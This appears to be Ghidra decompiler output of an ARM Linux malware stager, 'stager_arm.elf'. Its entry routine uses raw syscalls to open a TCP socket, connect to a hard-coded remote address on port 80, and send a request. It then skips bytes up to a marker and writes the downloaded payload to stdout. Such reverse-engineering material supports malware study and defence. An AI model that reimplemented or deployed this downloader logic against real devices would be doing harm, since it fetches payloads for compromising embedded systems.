/*
 * Decompiled by Ghidra 11.4.3
 * Program: stager_arm.elf
 * Arch: ARM:LE:32:v8
 */

// ---------------------------------------------------------
// Function: FUN_00010074 @ 00010074
// ---------------------------------------------------------

int FUN_00010074(char *param_1)

{
  char cVar1;
  int iVar2;
  char *pcVar3;
  
  pcVar3 = param_1;
  do {
    iVar2 = (int)pcVar3 - (int)param_1;
    cVar1 = *pcVar3;
    pcVar3 = pcVar3 + 1;
  } while (cVar1 != '\0');
  return iVar2;
}


// ---------------------------------------------------------
// Function: FUN_00010090 @ 00010090
// ---------------------------------------------------------

void FUN_00010090(undefined4 param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4,
                 undefined4 param_5)

{
  undefined4 uStack_c;
  undefined4 uStack_8;
  undefined4 uStack_4;
  
  software_interrupt(0);
  uStack_c = param_1;
  uStack_8 = param_2;
  uStack_4 = param_3;
  FUN_000101dc(param_1,param_2,param_3,param_5,0x119,&uStack_c);
  return;
}


// ---------------------------------------------------------
// Function: FUN_000100a4 @ 000100a4
// ---------------------------------------------------------

void FUN_000100a4(undefined4 param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4,
                 undefined4 param_5)

{
  undefined4 uStack_c;
  undefined4 uStack_8;
  undefined4 uStack_4;
  
  software_interrupt(0);
  uStack_c = param_1;
  uStack_8 = param_2;
  uStack_4 = param_3;
  FUN_000101dc(param_1,param_2,param_3,param_5,3,&uStack_c);
  return;
}


// ---------------------------------------------------------
// Function: FUN_000100b8 @ 000100b8
// ---------------------------------------------------------

void FUN_000100b8(undefined4 param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4,
                 undefined4 param_5)

{
  undefined4 uStack_c;
  undefined4 uStack_8;
  undefined4 uStack_4;
  
  software_interrupt(0);
  uStack_c = param_1;
  uStack_8 = param_2;
  uStack_4 = param_3;
  FUN_000101dc(param_1,param_2,param_3,param_5,4,&uStack_c);
  return;
}


// ---------------------------------------------------------
// Function: FUN_000100cc @ 000100cc
// ---------------------------------------------------------

void FUN_000100cc(undefined4 param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4,
                 undefined4 param_5)

{
  undefined4 local_c;
  undefined4 uStack_8;
  undefined4 local_4;
  
  software_interrupt(0);
  local_c = param_1;
  uStack_8 = param_2;
  local_4 = param_3;
  FUN_000101dc(param_1,param_2,param_3,param_5,0x11b,&local_c);
  return;
}


// ---------------------------------------------------------
// Function: FUN_000100e0 @ 000100e0
// ---------------------------------------------------------

void FUN_000100e0(void)

{
  uint uVar1;
  int iVar2;
  undefined4 uVar3;
  uint uVar4;
  undefined4 local_120;
  undefined4 uStack_11c;
  byte local_110 [256];
  
  uVar1 = DAT_00010194;
  iVar2 = FUN_00010074(DAT_00010190);
  local_120 = 0x50000002;
  uStack_11c = DAT_00010198;
  uVar3 = FUN_00010090(2,1,0);
  FUN_000100cc(uVar3,&local_120,0x10);
  uVar4 = 0;
  FUN_000100b8(uVar3,DAT_0001019c,iVar2 + 0x12);
  do {
    iVar2 = FUN_000100a4(uVar3,local_110,1);
    if (iVar2 != 1) break;
    uVar4 = (uint)local_110[0] | uVar4 << 8;
  } while (uVar4 != uVar1);
  while (iVar2 = FUN_000100a4(uVar3,local_110,0x100), 0 < iVar2) {
    FUN_000100b8(1,local_110);
  }
  return;
}


// ---------------------------------------------------------
// Function: entry @ 000101a0
// ---------------------------------------------------------

void entry(void)

{
  uint uVar1;
  int iVar2;
  undefined4 uVar3;
  uint uVar4;
  undefined4 uStack_120;
  undefined4 uStack_11c;
  byte abStack_110 [256];
  
  uVar1 = DAT_00010194;
  iVar2 = FUN_00010074(DAT_00010190);
  uStack_120 = 0x50000002;
  uStack_11c = DAT_00010198;
  uVar3 = FUN_00010090(2,1,0);
  FUN_000100cc(uVar3,&uStack_120,0x10);
  uVar4 = 0;
  FUN_000100b8(uVar3,DAT_0001019c,iVar2 + 0x12);
  do {
    iVar2 = FUN_000100a4(uVar3,abStack_110,1);
    if (iVar2 != 1) break;
    uVar4 = (uint)abStack_110[0] | uVar4 << 8;
  } while (uVar4 != uVar1);
  while (iVar2 = FUN_000100a4(uVar3,abStack_110,0x100), 0 < iVar2) {
    FUN_000100b8(1,abStack_110);
  }
  return;
}


// ---------------------------------------------------------
// Function: FUN_000101dc @ 000101dc
// ---------------------------------------------------------

uint FUN_000101dc(uint param_1)

{
  int *piVar1;
  
  if (param_1 < 0xfffff001) {
    return param_1;
  }
  piVar1 = (int *)FUN_00010204();
  *piVar1 = -param_1;
  return 0xffffffff;
}


// ---------------------------------------------------------
// Function: FUN_00010204 @ 00010204
// ---------------------------------------------------------

int FUN_00010204(void)

{
  int iVar1;
  
  iVar1 = coproc_movefrom_User_R_Thread_and_Process_ID();
  return iVar1 + -0x5c;
}


